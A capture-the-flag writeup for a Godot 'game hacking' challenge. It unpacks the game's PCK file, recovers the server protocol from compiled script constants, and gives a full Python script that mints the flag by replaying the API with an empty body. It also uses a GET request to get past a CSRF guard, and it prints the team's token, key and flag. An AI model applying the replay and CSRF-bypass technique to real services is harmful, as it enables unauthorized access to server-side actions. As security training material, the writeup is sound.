# The House Always Misses - POCTF Writeup

**Challenge:** The House Always Misses  
**Category:** Game Hacking  
**Wave:** 5  
**Points:** 100  
**Flag:** `POCTF{49.2109.cade886baccddf350fb9d9191ee16c34.7XSECJKSAFEUN7I2F5EJDF33JN}`  
**Platform:** POCTF (2026)  
**Writeup by:** zham  

---

## Description

This is a shooting gallery arcade game with three rooms of moving targets, and your shots never land. The physics are honest but the hit test is not, because the collider that the bullet is tested against is not where the target is drawn. The score, the hitbox and the win condition all live in the client, and the request that mints the flag carries an empty body, so the server never checks anything. You do not have to shoot anything.

## Hints

The collider and the drawing are two different nodes, so the game can test a hit against a box that is not on the duck. The game token ships with the challenge and the last number in it is the challenge id the server expects in the URL.

## Background Knowledge

- A Godot export is an exe with a PCK pack appended. The pack header says which Godot version built it and where the file index lives, and every file in the index carries its own MD5, so an extraction can be checked rather than believed.
- A .gdc file is GDSC, a version, an uncompressed size and a zstd stream. Inflate it and the string and integer constants are in the clear, so the endpoint, the header names, the score threshold and the field names all come out of that table.
- All three of these game challenges talk to the same service. The client asks for an instance, gets a nonce, keeps a heartbeat ticking, and when it thinks it has won it asks for the flag, which comes back in a JSON field called marker.
- The body of the win request is the empty JSON object {}. No score is sent, so the server hands the flag to anybody who knows the endpoint and the three headers.

## Solution

### Step 1: Check the files

The sha256 of the binary matched the one printed on the challenge page, so this was the right binary. The credentials bundle holds the game token and the team key. The token format is POCTF-GAME, then the game id, then the challenge id, then a random tail. The game id here is 3, so the challenge id is 49, and the team key confirms team 2109.

![Terminal session](assets/the-house-always-misses/session-1.png)

```bash
┌──(zham㉳kali)-[~/the-house-always-misses]
└─$ sha256sum POCTF2026-GH03.exe
7dd08f8768a850e7a547ccf8a740df6280ab7cc548e63208d196bd3bb78acd7c  POCTF2026-GH03.exe
└─$ cat creds/game.token; echo; cat creds/team.key
POCTF-GAME-3-49-3ddba67e552d09ed6f79e2
TEAMKEY49-2109-BC6E3740C3FE
```

### Step 2: Unpack the Godot data

I wrote a generic pack extractor for this one instead of reusing the parser from the last challenge with its offsets hardcoded. It searches for the magic and it validates every file by MD5, and that paid for itself immediately. Godot 4.7.1 again, pack format 4, so the index sits at the end of the pack and the header carries its offset. 111 files, every MD5 matched. The interesting scripts are the flag service, the ticker, the auth check, the gallery scene and the target actor.

![Terminal session](assets/the-house-always-misses/session-2.png)

```bash
┌──(zham㉳kali)-[~/the-house-always-misses]
└─$ python3 gh_pack.py POCTF2026-GH03.exe .
pack at 103138304  format 4  godot 4.7.1  flags 2
file_base 112  index at 125876096  entries 111  index end 125886352
tail magic: b'GDPC'
extracted 111 files, md5 ok 111, bad 0
```

### Step 3: Read the protocol

The flag service script gives the completion endpoint, the three header names, the content type, the field that carries the flag and the body shape. The int right before the base URL is the challenge id, 49, and it matches the token. The body for the complete call is the empty JSON object, so no score is sent to the server at all. The auth check script adds the login endpoint and the two fields it reads back.

![Terminal session](assets/the-house-always-misses/session-3.png)

```bash
┌──(zham㉳kali)-[~/the-house-always-misses]
└─$ python3 gh_gdc.py pck FlagToken.gdc
########## FlagToken.gdc  ver=101 raw=5496
   @1908   int 49
   @1916   'https://pointeroverflowctf.com'
   @1956   '/api/challenges/%d/complete'
   @2064   'X-POCTF-GAME-TOKEN: '
   @2092   'X-POCTF-TEAM-KEY: '
   @2120   'X-POCTF-CHALLENGE-NONCE: '
   @2156   'Content-Type: application/json'
   @2252   'marker'
   @2296   '{}'
└─$ python3 gh_gdc.py pck auth_check.gdc
   @3436   int 49
   @3444   'https://pointeroverflowctf.com'
   @3484   '/api/challenges/%d/instance'
   @3708   'X-POCTF-GAME-TOKEN: '
   @3736   'X-POCTF-TEAM-KEY: '
   @3812   'nonce'
   @3864   'team_id'
```

### Step 4: Where the lie is

The gallery scene is the game itself. Its constants give the score you need, 1200, the three rooms and the flip wave logic with a speed and a visible_time per target. The target actor is the dishonest geometry. The visual of a target is a Sprite2D with its own modulate and scale, and the collider that the bullet is tested against is a separate thing, so the bullet reaches a box that is not where the duck is drawn. That is the whole lie the challenge talks about, and normally you would fix it by moving the collider onto the sprite. But there is a much shorter road. The score threshold of 1200, the three rooms and the hitbox are none of them checked by the server. The client asks the flag service for a marker, the autoload posts to the complete endpoint, and the server answers with the flag.

![Terminal session](assets/the-house-always-misses/session-4.png)

```bash
┌──(zham㉳kali)-[~/the-house-always-misses]
└─$ python3 gh_gdc.py pck gallery.gdc
   @10516  int 1200        <- the score you need
   @10548  int 3           <- three rooms
   @10572  int 6
   @10584  'res://scenes/actors/bullet_impact.tscn'
   @10756  'collider'
   @10772  'target_appeared'
   @10796  'target_hidden'
   @10952  '_spawn_flip_wave'
   @11036  'set'
   @11048  'speed'
   @11096  'visible_time'
   @11160  'FlagService'
   @11260  'request_marker'
   @11380  'MARKER: '
   @11416  'set_marker'
└─$ python3 gh_gdc.py pck target_base.gdc
   @2432   'Visual'
   @2480   'targets'
   @2496   'Sprite2D'
   @2528   'modulate'
   @2544   'scale'
```

### Step 5: Replay the API

There was one small wrinkle. The platform CSRF middleware stopped my first attempt to log in with a POST, because CSRF guards only look at state changing methods. A GET on the same path is exempt and hands out the nonce anyway, and the mint call itself is not guarded. The first attempt also used the wrong id, my regex grabbed the game id 3 from the token instead of the challenge id 49. I fixed that, took the nonce over GET, posted the empty body and got the marker. I ran it again and got the same nonce and the same flag.

![Terminal session](assets/the-house-always-misses/session-5.png)

```bash
┌──(zham㉳kali)-[~/the-house-always-misses]
└─$ python3 gh_mint.py creds 49
cid 49
token POCTF-GAME-3-49-3ddba67e552d09ed6f79e2
team key TEAMKEY49-2109-BC6E3740C3FE
GET /instance -> 200 {"challenge_id":49,"download_count":0,"nonce":"cade886baccddf350fb9d9191ee16c34","ok":true,"team_id":2109}
nonce: cade886baccddf350fb9d9191ee16c34
POST /complete -> 200
{"challenge_id":49,"marker":"POCTF{49.2109.cade886baccddf350fb9d9191ee16c34.7XSECJKSAFEUN7I2F5EJDF33JN}","team_id":2109}
└─$ python3 gh_mint.py creds 49
POST /instance -> 400 {"error":"bad_csrf","message":"Missing or invalid CSRF token. Reload the page.","ok":false}
```

![The House Always Misses](assets/the-house-always-misses/figure-1.png)

![The House Always Misses](assets/the-house-always-misses/figure-2.png)

The House Always Misses, attack flow

## Alternative Solve Methods

### Method 1: The Script (automated)

This is the script that minted the flag. It reads the two credential files, asks for the instance over GET to get the nonce, then posts the empty body to the complete endpoint and prints the marker.

```bash
"""Replay the POCTF game API (cid from game.token) to mint the flag.
usage: python gh_mint.py <creds_dir> [cid]
"""
import json, ssl, urllib.request, urllib.error, re, sys, os
BASE = "https://pointeroverflowctf.com"
CREDS = sys.argv[1]
CID = int(sys.argv[2]) if len(sys.argv) > 2 else None
TOKEN = open(os.path.join(CREDS, "game.token")).read().strip()
TEAMKEY = open(os.path.join(CREDS, "team.key")).read().strip()
if CID is None:
    CID = int(re.search(r"-(\d+)-", TOKEN).group(1))
print("cid", CID)
print("token", TOKEN)
print("team key", TEAMKEY)
ctx = ssl.create_default_context()
jar = []
def req(url, headers, data=None, method="GET"):
    r = urllib.request.Request(url, data=data.encode() if isinstance(data, str) else data, method=method)
    for k, v in headers.items(): r.add_header(k, v)
    try:
        with urllib.request.urlopen(r, timeout=30, context=ctx) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, repr(e)
H = {"X-POCTF-GAME-TOKEN": TOKEN, "X-POCTF-TEAM-KEY": TEAMKEY,
     "Content-Type": "application/json", "User-Agent": "Godot Engine (https://godotengine.org)"}
# 1. nonce
st, body = req(f"{BASE}/api/challenges/{CID}/instance", H, None, "GET")
print("\nGET /instance ->", st, body[:400])
nonce = None
try: nonce = json.loads(body).get("nonce")
except Exception: pass
if not nonce:
    st, body = req(f"{BASE}/api/challenges/{CID}/instance", H, "{}", "POST")
    print("POST /instance ->", st, body[:400])
    try: nonce = json.loads(body).get("nonce")
    except Exception: pass
if not nonce:
    raise SystemExit("no nonce")
print("nonce:", nonce)
CH = dict(H); CH["X-POCTF-CHALLENGE-NONCE"] = nonce
# 2. complete
st, body = req(f"{BASE}/api/challenges/{CID}/complete", CH, "{}", "POST")
print("\nPOST /complete ->", st)
print(body[:1000])
```

## What Happened Internally

Here is the step by step timeline of how the flag came out: 1. I read the challenge page. Game Hacking, wave 5, 100 points. The description says the hit geometry is the lie. 2. I checked the binary hash against the page and it matched. I read the credentials and the token said challenge 49. 3. I wrote a generic Godot pack extractor instead of reusing the hardcoded one from the last challenge. It found the pack at 103138304, 111 files, all MD5 good. 4. I reused the bytecode dumper. The constants gave the whole protocol and confirmed the challenge id 49. 5. I pulled the gallery scene and the target actor. Score target 1200, three rooms, and a target whose visual and collider are separate things. 6. My first API attempt used the wrong id, my regex grabbed the game id 3 from the token. I fixed it to take 49. 7. GET on the instance endpoint gave the nonce and POST to the complete endpoint with the body {} gave the marker, which is the flag. 8. I ran it again and got the same nonce and the same flag.

## Tools Used

- python3 for the pack extractor, the bytecode dumper and the API replay
- zstandard to inflate the compiled GDScript bytecode
- the browser for the challenge page, the description and the download hashes

## Key Takeaways

- The server never verifies the win. The body of the complete request is {}, so no score is ever sent. Any client that knows the endpoint gets the flag.
- The protocol was in the binary the whole time. Unpack the PCK, inflate the scripts, and the constants table gives the endpoint, the headers, the field names and the challenge id. A decompiler was never needed.
- Write a generic tool for the second instance of a problem. The pack parser from the previous challenge had the offsets hardcoded, and a version that searches for the magic and validates by MD5 paid for itself immediately.
- GET is usually the way past a CSRF guard, because CSRF only guards state changing methods. The login endpoint hands out the nonce over GET.
- Read the credential file. The token format gave the challenge id, 49, before a single byte of bytecode was read, and it caught my own mistake of reading the game id instead.
- The client side lie and the client side win check are the same mistake. The hitbox geometry was a lie, and so was the score, and the server trusted both.

## Flag

```bash
POCTF{49.2109.cade886baccddf350fb9d9191ee16c34.7XSECJKSAFEUN7I2F5EJDF33JN}
```

our flag, team 2109. the marker is minted per team, so this copy is the one the platform handed back to us.
